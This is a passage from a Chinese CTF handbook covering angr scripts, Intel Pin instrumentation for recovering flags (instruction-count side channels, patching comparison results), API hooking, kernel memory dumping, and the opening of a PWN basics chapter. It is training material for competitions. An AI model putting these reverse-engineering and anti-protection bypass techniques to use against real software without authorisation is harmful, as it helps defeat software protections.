avoids = [...] # 提取的数据
avoids.append(0x110EC+0x400000) # 不会成功输出 flag 的位置
proj = angr.Project('./sakura')
state = proj.factory.entry_state()
simgr = proj.factory.simulation_manager(state)
simgr.one_active.options.add(angr.options.LAZY_SOLVES)
simgr.explore(find=(0x110CA+0x400000), avoid=avoids)
found = simgr.one_found
text = found.solver.eval(found.memory.load(0x612040, 400), cast_to=bytes)
h = hashlib.sha256(text)
flag = 'hitcon{'+h.hexdigest()+'}'
print(flag)
```

短暂等待 55 秒后，我们的脚本成功输出了 flag。

与前面的示例类似，这个脚本也有优化的空间。例如，跳过读取 flag 的初始步骤，直接将输入放入内存。

```python
state = proj.factory.blank_state(addr = (0x110BA + 0x400000))
simfd = state.posix.get_fd(0)
data, real_size = simfd.read_data(400)
state.memory.store(0x6121E0, data)
```

此外，此验证函数中调用 `sub_110F4` 和 `sub_1110E` 函数的次数非常高（见图 5.98），这些函数的逻辑非常简单，可以手动分析并用自己实现的函数替换。

![Functions flow graph](img/506531_1_En_5_Fig98_HTML.png)

图 5.98



这些函数无法被 `hook_symbol` 钩住，但 angr 支持钩住特定地址。对于这些简单函数，完全可以钩住它们被调用的位置，并用我们自己的实现替换其逻辑。（注意：`t` 数组是这些函数被调用的位置。）

```python
def set_hook(addrs, hooks):
    for i in addrs:
        proj.hook(i, hook=hooks, length=5)

def my_sub_11146(state):
    state.regs.rax = state.regs.rdi + 24
    return

t = [...]
set_hook(t, my_sub_11146)
```

所有调用 `sub_11146` 的地址都被替换为自己的函数，而调用指令占用 5 个字节，因此第三个参数 `length` 为 5。或者，更简单地说，如果第二个函数传入的是一个 `SimProcedure` 类，那么 angr 会直接将该地址钩住为一个函数。

```python
class MY_sub_11146(angr.SimProcedure):
    def run(self, a):
        return a + 24

proj.hook((0x400000 + 0x11146), hook=MY_sub_11146())
```

最终，优化后的脚本仅用 41 秒就解决了逆向挑战。这是解决该挑战的唯一方法。

#### 5.7.1.3 Angr 总结

本节仅描述了 angr 功能的一小部分。如果你想熟练地在 CTF 中使用 angr，最好阅读 angr 的文档，以及各战队在比赛后发布的脚本和官方示例。本节使用的示例来自 angr 的官方示例。读者可以在 `angr/angr-doc/examples` 下找到原始程序并自行研究。

### 5.7.2 二进制插桩

插桩是一种在程序中插入探针的技术，用于在保持程序逻辑完整性的同时，收集探针执行时的运行时信息。插桩通常用于以下两种方式。

*   程序分析、性能分析、错误检测、捕获和重放。
*   程序行为模拟，改变程序行为并模拟不支持的指令。

插桩向程序中插入额外的代码。根据插桩的实现方式，插桩可分为两类：源代码插桩和二进制插桩。

源代码插桩需要程序的源代码。插桩框架会自动在源代码中插入探针，以跟踪程序的运行时信息。在源代码中插入探针后，我们需要重新编译和链接程序以生成插桩后的程序。假设我们想测试程序的代码覆盖率，我们需要在每个分支后插入探针，以记录程序是否执行了该分支。

插桩前后的代码如下。

**源程序**

```c
void foo() {
    bool found = false;
    for (int i = 0; i < 100; ++i) {
        if (i == 50)
            break;
        if (i == 20)
            found = true;
    }
    printf("foo\n");
}
```

**插桩后的程序**

```c
void foo() {
    bool found = false;
    inst[0] = 1;
    for (int i = 0; i < 100; ++i) {
        if (i == 50) {
            inst[1] = 1;
            break;
        }
        if (i == 20) {
            inst[2] = 1;
            found = true;
        }
    }
    inst[3] = 1;
    printf("foo\n");
    inst[4] = 1;
}
```

二进制插桩不需要程序的源代码，可以在编译后的二进制程序上进行。二进制插桩有两种类型，如下所示。

*   静态二进制插桩：在运行前插入额外的指令和数据，并生成修改后的二进制文件。
*   动态二进制插桩：在程序运行时插入额外的代码和数据，而不修改当前可执行文件。

对于 x86 架构，假设你需要跟踪程序执行了多少条指令，你可以这样做。

```assembly
PUSH EBP
COUNTER++;
MOV EBP, ESP
COUNTER++;
PUSH EBX
COUNTER++;
```

与源代码级插桩相比，二进制插桩与语言无关，不需要程序的源代码或重新编译程序。二进制动态插桩比二进制静态插桩更强大，它可以在程序运行时插入，并能处理动态生成的代码（如脱壳），适用于更广泛的场景。

由于 CTF 逆向挑战通常只给出程序的二进制文件，因此如果将插桩技术应用于 CTF，则需要二进制插桩。

### 5.7.3 Pin

Pin 是由 Intel 开发的二进制动态插桩引擎，支持 32/64 位 Windows、Linux、Mac、Android，并提供丰富的 C/C++ API 来开发其 `pintools`。`pintool` 非常强大，甚至可以插桩数据库、Web 浏览器等。存根代码经过编译和优化，以减少插入存根时产生的额外开销。

#### 5.7.3.1 环境配置

Pin 本身开箱即用，由于它是 Intel 开发的引擎，官方默认的开发环境可能有点旧。本节将介绍如何为 Pintool 的开发和使用配置一个方便可用的环境。

首先，访问官方网站，下载适合你平台的 Pin 环境。本节配置的版本是 `Pin-3.7-97619-g0d0c92f4f-msvc-windows`。解压下载的归档文件，你会在目录中看到默认的 `pin.exe` 文件，它是 32 位的。由于 pin 依赖于架构，有 32 位和 64 位版本，为方便起见，本节将其分为 `pin32` 和 `pin64`。将当前目录下的 `pin.exe` 重命名为 `pin.bak`，并创建一个新的 `pin32.bat`，填入以下代码。

```batch
@echo off
%~dp0\ia32\bin\pin.exe %*
```

这创建了一个指向 32 位 `pin.exe` 的快捷方式。

然后创建 `pin64.bat`，代码类似，只需将 "ia32" 改为 "intel64"。接着将当前目录添加到环境变量 `PATH` 中，打开命令行，输入命令 "pin32" 或 "pin64"。如果配置正常，结果如图 5.99 所示。

![使用 pin32 和 pin64](img/506531_1_En_5_Fig99_HTML.png)

图 5.99

Pin 提供的工具通常不能满足 CTF 挑战的要求，因此你需要使用 Pin 提供的 API 开发自己的 Pintool。Intel 提供的示例代码位于 `source\tools\MyPinTool` 目录中，你需要使用 Visual Studio 来开发 Pintool。本节的开发环境是 Visual Studio 2017。

如果构建成功，则编译成功。在生成 `MyPinTool.dll` 的目录中打开命令行，输入以下命令。

![生成日志](img/506531_1_En_5_Figa_HTML.gif)

在当前目录生成一个 `log.log`，记录程序执行的基本块和指令数量，见图 5.100。

![log.log 文件](img/506531_1_En_5_Fig100_HTML.png)

图 5.100

图 5.101 中显示的错误是因为 32 位 pintool 不支持 Windows 10，需要在 Windows 7 或 Windows 8 虚拟机中编译和运行。

![pin32 错误信息](img/506531_1_En_5_Fig101_HTML.png)

图 5.101

#### 5.7.3.2 使用 Pintool

编译后的 Pintool 在 Windows 上以 DLL 形式存在，在 Linux 上以 so 形式存在，可用于直接启动程序（见图 5.102）或附加到现有程序（见图 5.103）。

![使用 pin32 启动程序](img/506531_1_En_5_Fig102_HTML.png)

图 5.102

![使用 pin32 附加程序](img/506531_1_En_5_Fig103_HTML.png)

图 5.103

#### 5.7.3.3 Pintool 基本框架

本节使用 Windows 上 Pin 自带的 `MyPintool` 作为框架来解释流程。



`MyPintool`主函数的基本框架如下。

```c
int main(int argc, char *argv[]) {
    // Initialize the PIN runtime library
    // If the argument has -h, then output the help information, i.e., call the Usage function.
    if (PIN_Init(argc, argv)) {
        return Usage();
    }
    string fileName = KnobOutputFile.Value();
    if (!fileName.empty()) {
        out = new std::ofstream(fileName.c_str());
    }
    if (KnobCount) {
        TRACE_AddInstrumentFunction(Trace, 0); // Register the function that will be executed when the instruction trace is executed.
        PIN_AddThreadStartFunction(ThreadStart, 0); // Register the function to be executed at the start of each thread.
        PIN_AddFiniFunction(Fini, 0); // Register the function to be executed at the end of execution.
    }
    PIN_StartProgram(); // Start the program, the function does not return
    return 0;
}
```

`Pintool`将首先执行`PIN_Init`来初始化 Pin 运行时库。如果参数包含`-h`或初始化失败并报错，它将输出工具的帮助信息，即调用`Usage`函数，参见图 5.104。

![图 5.104 pin64 usage](img/506531_1_En_5_Fig104_HTML.png)

之后，`Pintools`将根据命令行参数初始化`fileName`变量。`KnobOutputFile`和`KnobCount`的定义见图 5.105。`-O`参数将设置`KnobOutputFile`的值（默认为空），`-count`参数将设置`KnobCount`的值（默认为 1）。设置了`KnobCount`后，会注册三个插桩函数，并调用`PIN_StartProgram`来运行被插桩的程序（`PIN_StartProgram`不会返回）。

![图 5.105 KnobOutputFile 和 KnobCount 的定义](img/506531_1_En_5_Fig105_HTML.png)

Pin 提供的插桩类型见表 5.8。

**表 5.8 Pin 提供的插桩类型**

| 插桩粒度 | API | 执行时机 |
| --- | --- | --- |
| 指令级插桩 | `INS_AddInstrumentFunction` | 执行新的指令时 |
| 轨迹级插桩 | `TRACE_AddInstrumentFunction` | 执行新的轨迹时 |
| 镜像级插桩 | `IMG_AddInstrumentFunction` | 加载新的镜像时 |
| 例程级插桩 | `RTN_AddInstrumentFunction` | 执行新的函数时 |

在指令级插桩中，当执行一条新指令时，Pin 会进行插桩。换句话说，Pin 可以自动对动态生成的代码进行插桩，因此你可以使用 Pin 来处理加壳程序。

轨迹级插桩可以看作是基本块级别的插桩，但 Pin 定义的基本块比通常定义的更多。轨迹级插桩在基本块的顶部被调用，如果在执行过程中生成了一个新的基本块（例如，一个分支），就会生成一个新的轨迹，它具有与上述指令级插桩相同的特性，使得处理动态生成的代码更加容易。

镜像级插桩和例程级插桩依赖于符号信息，需要在调用`PIN_Init`之前调用`PIN_InitSymbols`对程序进行符号分析。

`Trace`函数如图 5.106 所示；`TRACE_BblHead`函数获取当前轨迹的基本块头部，使用`BBL_Next`遍历所有基本块，并在基本块执行前插入`CountBbl`函数。通过调用该函数，将在每个基本块执行前统计所有指令和基本块的数量（图 5.107）。

![图 5.106 Trace 函数](img/506531_1_En_5_Fig106_HTML.png)

![图 5.107 CountBbl 函数](img/506531_1_En_5_Fig107_HTML.png)

因此，可以通过对基本块进行插桩来计算基本块的数量和程序执行的指令数，从而获得一个记录程序执行指令数的`Pintool`，参见图 5.108。

![图 5.108 log.log 文件](img/506531_1_En_5_Fig108_HTML.png)

本节介绍了`Pintool`的基本框架，更多 API 可在 Intel Pin 文档中查阅，地址为`https://software.intel.com/sites/landingpage/pintool/docs/97619/Pin/html/index.html`。

#### 5.7.3.4 CTF 实践：记录执行的指令数

本节描述如何使用此指令计数器来解决 CTF 挑战。

CTF 中的逆向挑战可以抽象为：给定一个输入字符串`flag`，通过某种算法`f`计算得到结果`enc`，然后将结果`enc`与程序中嵌入的数据进行比较。在`flag`中某些字节的改变只会影响`enc`中某些字节的情况下，可以考虑将`flag`分成多个段，对输入进行暴力攻击，并将算法`f`直接视为黑盒，而不对其进行逆向。要进行暴力攻击，需要找到某种方法来验证当前输入的一部分是否正确。考虑到在将数据与`enc`进行比较时，无论是手写的循环比较还是使用`memcmp`等库函数，`enc`和`data`相同的字节越多，执行的指令就越多。因此，我们可以使用执行的指令数作为标志，来验证当前输入的一部分是否正确。

对于逆向挑战，我们可以先使用 Pin 来验证当前程序是否满足上述要求。

本节的示例是`Hgame 2018 week4 re1`。由于轨迹级插桩的开销小于指令级插桩，我们不统计程序执行的指令数，而是统计程序执行的基本块数。

首先，根据提供的`MyPintool`示例创建一个新项目并配置环境。程序的整体框架如图 5.109 所示。

![图 5.109 程序的整体框架](img/506531_1_En_5_Fig109_HTML.png)

由于我们只关心程序自身运行时执行的基本块数量，而不关心外部 DLL 中的执行，因此需要使用`IMG_AddInstrumentFunction`来记录程序镜像的起始和结束地址，参见图 5.110。

![图 5.110 imageLoad 代码](img/506531_1_En_5_Fig110_HTML.png)

然后使用`TRACE_AddInstrumentFunction`进行轨迹级插桩，并根据轨迹的当前地址决定是否进行插桩，参见图 5.111。

![图 5.111 bblTrace 代码](img/506531_1_En_5_Fig111_HTML.png)

桩函数只需要记录基本块的数量，参见图 5.112，最后，打印记录的数据，参见图 5.113，其中结果输出到`stdout`以便进一步自动化处理。

![图 5.112 CountBbl 代码](img/506531_1_En_5_Fig112_HTML.png)

![图 5.113 Fini 代码](img/506531_1_En_5_Fig113_HTML.png)

编译后，我们使用示例程序进行了测试，运行正常，执行的基本块数量随输入长度的变化而变化，参见图 5.114。

![图 5.114 pin32 的运行结果](img/506531_1_En_5_Fig114_HTML.png)

然后可以使用 Python 来统计执行的基本块数量，如图 5.115 所示。

![图 5.115](img/506531_1_En_5_Fig115_HTML.png)




##### 图 5.115

使用 Python 统计基本块数量。

`calc_bbl` 使用 `subprocess` 获取当前 Payload 程序执行的基本块数量，`check_charset` 则遍历字符集并输出结果。运行结果如图 5.116 所示。

![](img/506531_1_En_5_Fig116_HTML.png)

##### 图 5.116

Python 脚本执行结果。

当输入为 3 时，执行的基本块数量与其他输入不同，因此考虑使用 `diff=2` 作为验证标志。上述字符集以 0 开头和结尾的原因是，如果 "}" 是正确输入，那么在后续再次验证 0 时必然会导致错误，这样就能观察到执行结果的变化，便于验证。

在自动化整个流程后，flag 被自动计算出来，如图 5.117 所示，并将 flag 输入程序进行验证，发现了一个错误，如图 5.118 所示。

![](img/506531_1_En_5_Fig117_HTML.png)

##### 图 5.117

计算 flag。

![](img/506531_1_En_5_Fig118_HTML.png)

##### 图 5.118

验证 flag。

由于在 flag 验证正确后会执行一些额外操作，因此执行的基本块数量差异不仅仅是 2。分析结果后，我们发现字母 b 可能是正确的字符，如图 5.119 所示。补全 flag 后我们可以通过验证，如图 5.120 所示。

![](img/506531_1_En_5_Fig119_HTML.png)

##### 图 5.119

找到字母 b。

![](img/506531_1_En_5_Fig120_HTML.png)

##### 图 5.120

验证 flag。

### 5.7.3.5 CTF 实战：记录指令轨迹

直接分析 OLLVM 非常困难，因为它混淆了程序的控制流，但如果你使用 Pin 记录程序执行过的基本块，就可以获得程序的执行流程，这将有助于我们进行逆向分析。

本节的示例是对 Pediy CTF 2018 挑战赛题目：Wailing Wall 的逆向分析。进入 main 函数后，你在 IDA 流程图中会面对一堵墙，如图 5.121 所示。

![](img/506531_1_En_5_Fig121_HTML.png)

##### 图 5.121

IDA 控制流图。

我们考虑使用 Pin 对基本块进行插桩，并记录基本块的执行流程。首先，基于 `MyPintool` 创建一个新的 Pintool 项目并配置环境。为了可配置性和优化性能，为 Pintool 添加了三个可配置参数，如图 5.122 所示。

![](img/506531_1_En_5_Fig122_HTML.png)

##### 图 5.122

Pintool 配置。

由于程序运行时开启了 ASLR，基地址会与 IDA 中的不同，因此需要将 IDA 中程序的基地址传递进去，以生成易于分析的日志。考虑到只需要记录验证函数的基本块执行流程，需要传递函数的边界，以减少需要记录的地址数量和性能损失。

为了处理基地址问题，需要在程序镜像加载时调用 `IMG_AddInstrumentFunction` 进行插桩，如图 5.123 所示，其中 `translateIP` 将当前地址转换为 IDA 中的地址。

![](img/506531_1_En_5_Fig123_HTML.png)

##### 图 5.123

插桩。

接下来是最关键的记录 IP，如图 5.124 所示。

![](img/506531_1_En_5_Fig124_HTML.png)

##### 图 5.124

记录 IP。

`myTrace` 函数判断当前基本块的 IP，如果它在 check 函数的区间内，则进行详细处理。（考虑到篇幅，这里只记录已执行地址的集合以供后续使用。如果需要记录指令序列，可以自行修改代码。）这就完成了一个简单的 IP 记录 Pintool。编译并运行它，Pintool 会记录已执行的基本块，如图 5.125 所示。注意 `out` 是一个已打开的文件流，执行结束后需要关闭，否则可能会丢失部分信息。

![](img/506531_1_En_5_Fig125_HTML.png)

##### 图 5.125

运行 `pin32`。

`log.log` 包含记录的指令序列，如图 5.126 所示。由于地址无法直观显示哪些基本块被执行，可以使用 IDA 脚本为程序的基本块着色，标记那些已执行的块。由于篇幅限制，这里只给出为基本块着色的核心代码（见图 5.127；完整脚本见附录）。结果如图 5.128 所示。

![](img/506531_1_En_5_Fig126_HTML.png)

##### 图 5.126

指令序列。

![](img/506531_1_En_5_Fig127_HTML.png)

##### 图 5.127

为基本块着色的核心代码。

![](img/506531_1_En_5_Fig128_HTML.png)

##### 图 5.128

控制流图。

一旦我们获得了已执行基本块的信息，就可以轻松分析程序算法。如果你熟悉 IDAPython，也可以根据基本块的执行次数为其着色。由于篇幅限制，本节仅描述如何使用 Pin 记录指令执行，不深入分析 Wailing Wall 的具体算法。

### 5.7.3.6 CTF 实战：记录指令执行信息与修改内存

在 CTF 中，一些虚拟机逆向挑战赛题目专门实现了 `cmp` 指令来完成数据比较。在这种情况下，可以考虑使用 Pin 对此类指令进行插桩，追踪比较过程以猜测被逆向程序的内部算法。

本节以 China IISC 2018 的 `task_huwang-refinal-1` 为例。将程序拖入 IDA 并粗略分析后，发现挑战赛出题者实现了一个虚拟机，并且不难找到虚拟机的指令跳转表，如图 5.129 所示。

![](img/506531_1_En_5_Fig129_HTML.png)

##### 图 5.129

指令跳转表。

`sub_401400` 实现了一个比较指令（见图 5.130），比较结果存储在 `v1[5]` 中，对应的汇编代码如图 5.131 所示。

![](img/506531_1_En_5_Fig130_HTML.png)

##### 图 5.130

`sub_401400` 代码。

![](img/506531_1_En_5_Fig131_HTML.png)

##### 图 5.131

`sub_401400` 汇编代码。

考虑使用指令级插桩 `INS_AddInstrumentFunction` 对地址 `0x401412` 处的 `cmp` 指令进行插桩，以追踪 `eax` 和 `esi` 的值，如图 5.132 所示。

![](img/506531_1_En_5_Fig132_HTML.png)

##### 图 5.132

插桩代码。

`translateIP` 将当前指令地址转换为 IDA 中的指令地址，`IARG_REG_VALUE` 可以指定传递给被插桩函数的寄存器。

编写完成后，使用插桩测试程序。

注意：输入长度为 48，由大写字母和数字组成，条件的来源需要读者自行分析。




首先，假设标志位为`AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAABC`，然后使用 Pintool 追踪执行信息（图 5.133）。日志文件的内容如图 5.134 所示。

![](img/506531_1_En_5_Fig133_HTML.png)

图 5.133

运行`pin32`以追踪执行信息

![](img/506531_1_En_5_Fig134_HTML.png)

图 5.134

Pintool 的运行结果

最后一次比较是在`0xcbaaaaaa`和`0xebbaa84d`之间进行的。由于`0xcbaaaaaa`恰好是输入标志的最后 8 个字节，因此假设`0xebbaa84d`是真实标志的最后 8 个字节。

将输入更改为`AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAD48AABBE`，生成的日志文件如图 5.135 所示。

![](img/506531_1_En_5_Fig135_HTML.png)

图 5.135

Pintool 的运行结果

再进行几次测试，你几乎可以确定结尾部分是在与真实标志进行比较。

我们现在可以手动“应用”标志，但使用 Pin 可以自动化这一步骤。

如果你仔细观察`sub_401400`，你会看到当比较相等时`V1[5] = 0`。考虑使用 Pin 修改比较逻辑，以自动设置所有标志。

观察`sub_401400`的后半部分（见图 5.136），无论执行路径如何，它都会执行到`0x401457`，因此在此位置插入一个桩代码，并在比较标志时将`v1[5]`设置为 0，以自动化记录标志。

![](img/506531_1_En_5_Fig136_HTML.png)

图 5.136

`sub_401400`的后半部分代码

详细实现见图 5.137。

![](img/506531_1_En_5_Fig137_HTML.png)

图 5.137

插桩代码

当你观察比较标志时的日志，`esi`大于`0xff`，并且你将比较的标志存储到全局变量`flag`中，然后在执行`0x401457`指令之前插入函数`editResult`。由于`v1`的地址存储在`edi`寄存器中，因此需要将`edi`寄存器传递给该函数。`editResult`的具体实现如图 5.138 所示。

![](img/506531_1_En_5_Fig138_HTML.png)

图 5.138

`editResult`代码

由于我们的 Pintool 与程序运行在同一地址空间中，如果需要修改内存，可以直接通过`memcpy`完成，但 Pin 不推荐这样做，我们建议使用更安全的函数`PIN_SafeCopy`，它在遇到不可访问的地址时不会报告段错误。分析汇编代码，你会发现`v1[5]`的内存地址是`edi+0x14`，如果当前比较的数据是读取的标志，则将`v1[5]`设置为零，让程序正确比较以获取下一个标志。由于标志是反向比较的，因此在输出时也需要反转标志。

然后使用新生成的 Pintool 对挑战进行处理，见图 5.139。

![](img/506531_1_En_5_Fig139_HTML.png)

图 5.139

运行`pin32`

此时程序已经假设输入的标志是正确的，因为 Pintool 已将标志的比较变量设置为正确。

Pintool 生成的日志文件如图 5.140 所示。

![](img/506531_1_En_5_Fig140_HTML.png)

图 5.140

`pin32`的运行结果

可以看到标志已被写入日志文件，并且使用计算出的标志在不进行插桩的情况下输入挑战，验证通过，见图 5.141。

![](img/506531_1_En_5_Fig141_HTML.png)

图 5.141

验证标志

Pin 可以追踪指令执行信息、修改内存，其应用场景不仅限于虚拟机，读者应进一步探索。

#### 5.7.3.7 Pin 总结

Pin 是一个非常强大的插桩工具，与 IDA 一样，同一款软件在不同人手中会发挥不同的作用。正如古语所云：“工欲善其事，必先利其器”。由于篇幅有限，本节介绍的 Pin 用法只是“冰山一角”。真正的 CTF 没有固定套路，只有勤查文档、开拓思路，才能让 Pin 在 CTF 中发挥最大作用。

## 5.8 逆向中的特殊技术

在逆向过程中，某些通常应用于其他领域的技术可以发挥意想不到的作用。考察此类技术的挑战更恰当地归类为杂项。以下简要概述 CTF 中已使用过的技术。

### 5.8.1 Hook

逆向工程中的 Hook 指的是“钩住”某些函数，并用你自己编写的函数替换它们。可以看出，这与插桩有些相似，但不需要复杂的插桩框架，且执行速度损失极小。

以下是 TMCTF 2017 Reverse 400 的一个例子。该挑战的第一层是一个屏幕键盘（见图 5.142），字符的顺序每隔几秒就会变化一次，然后鼠标移动到一个按钮上。该程序受 VMProtect 保护，因此在短时间内逆向的可能性极低，需要其他操作来获取所有值。

![](img/506531_1_En_5_Fig142_HTML.png)

图 5.142

该挑战是一个屏幕键盘

VMProtect 在遇到系统的 API 调用时会退出虚拟机，因此我们可以使用 Hook。通过 Hook `SleepEx`函数，我们可以加速变化，并且由于移动鼠标需要使用`SetCursorPos` API，我们 Hook 它以获取每一轮的数据。这样，就可以获取所有数据。经过重组，你可以获得程序的第二层文件。

### 5.8.2 巧妙利用现有程序代码

当编译器优化不足时，包含库的程序在编译时会将整个库编译进二进制文件，这导致一些未使用的函数也出现在程序中。因为库的编写考虑了完整性，许多加密函数通常是成对出现的，并且它们经常被一起编译到程序中。

例如，对于*CTF 2019 reverse fanoGo 挑战，作者在 Golang 中编写了 Shannon Fano 编码算法，但也包含了解码函数，见图 5.143。

![](img/506531_1_En_5_Fig143_HTML.png)

图 5.143

编码函数和解码函数

更巧的是，这两个函数的原型极其相似。

```c
void __cdecl fano___Fano__Decode (fano_Fano_0 *f, string Bytes, string _r1)
void __cdecl fano___Fano__Encode(fano_Fano_0 *f, string plain, string _r1)
```

你可以看到第二个参数都是字符串。我们甚至可以直接将调用`fano___Fano__Decode`改为调用`fano___Fano__Encode`来获得正确的输入。

### 5.8.3 内存转储



这种方法实际上是“降级”：每个程序运行的环境由相应的更高层级系统提供，例如，可执行文件运行的环境由操作系统提供，而操作系统运行的环境则由虚拟机提供（如果是虚拟机系统）。在 CTF 中，可以使用具有更高权限和更高层级的工具来查看程序的内存，以观察程序执行的中间结果，查看其中是否有 flag 或是否包含所需的程序数据。这是一种非常有趣的方法，并且有多种实现方式。

对于 Windows 系统，要查看用户态程序内存，可以使用调试器；要查看内核驱动内存，可以使用高级的内核级系统维护工具，如`PCHunter`。在 HCTF 现场赛中，有一道逆向题，其驱动被`VMProtect`保护，这是一种极其复杂且保护程度很高的壳。这使得选手无法在短时间内逆向出算法。这道题看起来极其困难，但实际上，你可以直接使用`PCHunter`来转储驱动的内存空间。（注意：`PCHunter`软件可在`http://www.xuetr.com/?p=191`找到。请注意，尽管`PCHunter`支持 Windows 10，但由于 Windows 10 更新速度很快，作者经常无法及时更新软件。截至本文撰写时，Windows 10 已更新至 1909 版本，而`PCHunter`支持的版本仍停留在 1809。建议你始终保留一个较低版本的 Windows 虚拟机。）

对于 Mac 和 Linux 系统，也可以使用调试器来检查用户态应用程序的内存，但要检查内核内存，由于各种历史原因，这些系统缺乏合适的内核级系统维护工具，因此我们不得不使用更“高级”的系统——虚拟机。以 Mac 系统为例，CISCN 2018 的一道杂项题是内存取证，它提供了一个复杂的 macOS 内核扩展（`kext`），该扩展计算 flag 后触发 panic，但我们不知道如何在 macOS 中转储内核空间内存。我们可以通过修改 macOS 的`boot-args`来启用调试日志并禁用自动重启：`nvram boot-args="debug=0x546 kcsuffix=development pmuflags=1 kext-dev-mode=1 slide=0 kdp_match_name=en0 -v"`，这会使系统在应用程序触发 panic 后保持该状态供我们调试，并让我们更容易地抓取内存内容。VMWare 的虚拟内存文件保存在磁盘上的`vmem`文件中，因此你可以直接打开`vmem`文件，并通过搜索`"CISCN{"`来获取 flag。

有时你会遇到使用内核驱动来防止自身被调试的程序。例如，mimic defense 现场赛中的一道题就包含一个驱动。该驱动修改进程栈上的迷宫数组，并执行一些类似于 Rootkit 的操作，如隐藏进程、驱动反调试、Hooking 以及阻止进程打开等。程序后续的验证算法很简单：使用 WASD 键在迷宫中行走，因此关键在于获取真实的迷宫数组。我们可以使用内核调试，或者使用`PCHunter`绕过驱动保护，查看进程的线程列表并获取`TEB`的地址，参见图 5.144。

![Fig. 5.144](img/506531_1_En_5_Fig144_HTML.png)

图 5.144

获取`TEB`的地址

`TEB+8`偏移处的`StackBase`成员是该线程对应栈的地址，参见图 5.145。我们可以转储`TEB`的内存以获取栈的地址信息，然后继续转储程序对应地址的栈，即我们得到了目标迷宫数组。

![Fig. 5.145](img/506531_1_En_5_Fig145_HTML.png)

图 5.145

`NT_TIB`的结构体

## 5.9 总结

本章介绍了 CTF 中常用的逆向工程工具和方法，但 CTF 中的逆向挑战可能远不止于此，有时甚至可能出现一些无法运行、无法反编译的程序，这些挑战可能是物联网固件，或者是非常罕见的架构，如`nanoMIPS`。这将考验参赛者的基本技能和韧性。

在我看来，逆向没有所谓的“套路”；只有熟悉程序的运行机制、各种系统和架构的特性、以及各种加密解密方法，你才能在解决逆向挑战时更加得心应手。

无论是 CTF 还是实际工作，逆向最重要的是通过实践和积累经验来提高。希望读者能从本章阅读中有所收获，并勤加练习，以便在未来的比赛和实际工作中掌握这些内容，最终成为逆向领域的精英选手。

© 作者，经 Springer Nature Singapore Pte Ltd.独家许可，2022
Nu1L Team
CTFer 手册
[`doi.org/10.1007/978-981-19-0336-6_6`](https://doi.org/10.1007/978-981-19-0336-6_6)

# 6. PWN

Nu1L Team^(1 )(1)Nu1L Team，中国上海

你可能对“PWN”这个词感到困惑。“PWN”不像 Web 或 CRYPTO 那样代表特定含义。事实上，“PWN”是一个拟声词，代表黑客通过漏洞获取计算机访问权限时的“砰”声。它是一个源自动词 own 的俚语。简而言之，通过二进制漏洞获取计算机访问权限的过程称为 PWN。

## 6.1 PWN 基础知识

### 6.1.1 什么是 PWN？

在 CTF 中，PWN 选手通过利用二进制程序中的漏洞来造成内存破坏，从而获取远程计算机的访问权限，最终获得 flag。在大多数情况下，PWN 挑战是一个用 C/C++编写的可执行程序，并在服务器上运行。PWN 选手通过网络与服务器交互。出题者会在程序中留下漏洞，攻击者可以通过向远程服务器发送恶意数据来利用该程序，导致程序执行攻击者想要的代码，然后在远程服务器上获取 flag。

### 6.1.2 如何学习 PWN

逆向工程是 PWN 的基础。有时二进制安全被用来指代逆向工程和 PWN。二进制安全的入门门槛相对较高，需要长时间的学习和积累。这导致许多初学者在入门之前就放弃了。逆向工程是 PWN 所必需的，这反过来又导致了 PWN 选手的稀缺。

本章将重点介绍利用技术，由于篇幅限制，一些基础知识无法详细描述。如果在学习过程中有不理解的地方，可以花些时间学习基础知识。

二进制安全的核心知识主要分为四大类。

1.  编程语言和编译原理

通常，CTF 中的 PWN 挑战是用 C/C++编写的。为了编写漏洞利用脚本，必须学习像 Python 这样的脚本语言。此外，PWN 题目也可能用 C/C++以外的语言编写，例如 Java 或 Lua。因此，PWN 选手有必要学习一些广泛使用的编程语言。如果你想编写自动化漏洞分析工具，编译原理的知识将极其有益。

2.  汇编语言



汇编语言是逆向工程的核心，也是 PWN 初学者必须面对的第一道难关。如果涉足二进制安全领域，就无法绕开汇编语言。如果我们能理解 CPU 的工作原理，就能明白攻击者为何能通过漏洞让程序执行他们的代码。

## 3. 操作系统与计算机架构

操作系统作为计算机上运行的最重要的软件，常常是攻击者的目标。为了理解程序如何执行以及如何完成各种任务，PWNer 必须学习操作系统和计算机架构。CTF 中使用的许多技术也需要操作系统的某些特性。同时，要进行逆向工程以理解程序，操作系统的知识也是必不可少的。

## 4. 数据结构与算法

数据结构和算法一直广泛应用于编程中。对于逆向工程师而言，如果想理解程序中的逻辑，就必须理解程序所使用的算法和数据结构。

这与其说是二进制安全的核心，不如说是计算机科学的核心知识。如果把各种漏洞利用技术比作武侠小说中的各种招式，那么这些知识就是武术的“内功”。招式易学但有限，而提升“内功”的道路却永无止境。要提升水平，重要的不是学习各种花哨的漏洞利用技术，而是花时间打好基础。

不幸的是，一些程序员和安全专业人员急于学习各种漏洞利用技术，反而未能掌握计算机科学的核心。如果你真的想在 CTF 中表现出色并精通现实世界的漏洞，这些基础知识比漏洞利用技术更为重要。

### 6.1.3 Linux 基础

大多数 CTF PWN 挑战都使用 Linux 环境，因此有必要学习 Linux 的基础知识。以下是与 PWN 相关的 Linux 内容介绍。

#### 6.1.3.1 Linux 中的系统调用与函数调用

与 32 位 Windows 程序类似，32 位 Linux 程序在执行过程中也遵循栈平衡原则。`ESP`和`EBP`是栈指针和帧指针寄存器，`EAX`用于存放返回值。从源代码和编译结果（见图 6.1）可以看出，参数传递遵循传统的`cdecl`调用约定。函数参数从右向左压入栈，函数参数由调用者清理。

![图 6.1 源代码与汇编代码](img/506531_1_En_6_Fig1_HTML.png)

64 位 Linux 程序使用快速调用（fast call）传递参数。64 位与 32 位参数传递的区别在于，函数的前六个参数通过`RDI`、`RSI`、`RDX`、`RCX`、`R8`和`R9`传递。如果还有额外的参数，则与 32 位一样使用栈传递，见图 6.2。

![图 6.2 64 位汇编代码](img/506531_1_En_6_Fig2_HTML.png)

PWN 还需要直接调用操作系统提供的 API。与 Windows 使用“win32 api”调用系统 API 不同，简单的系统调用也是 Linux 的一个特点。

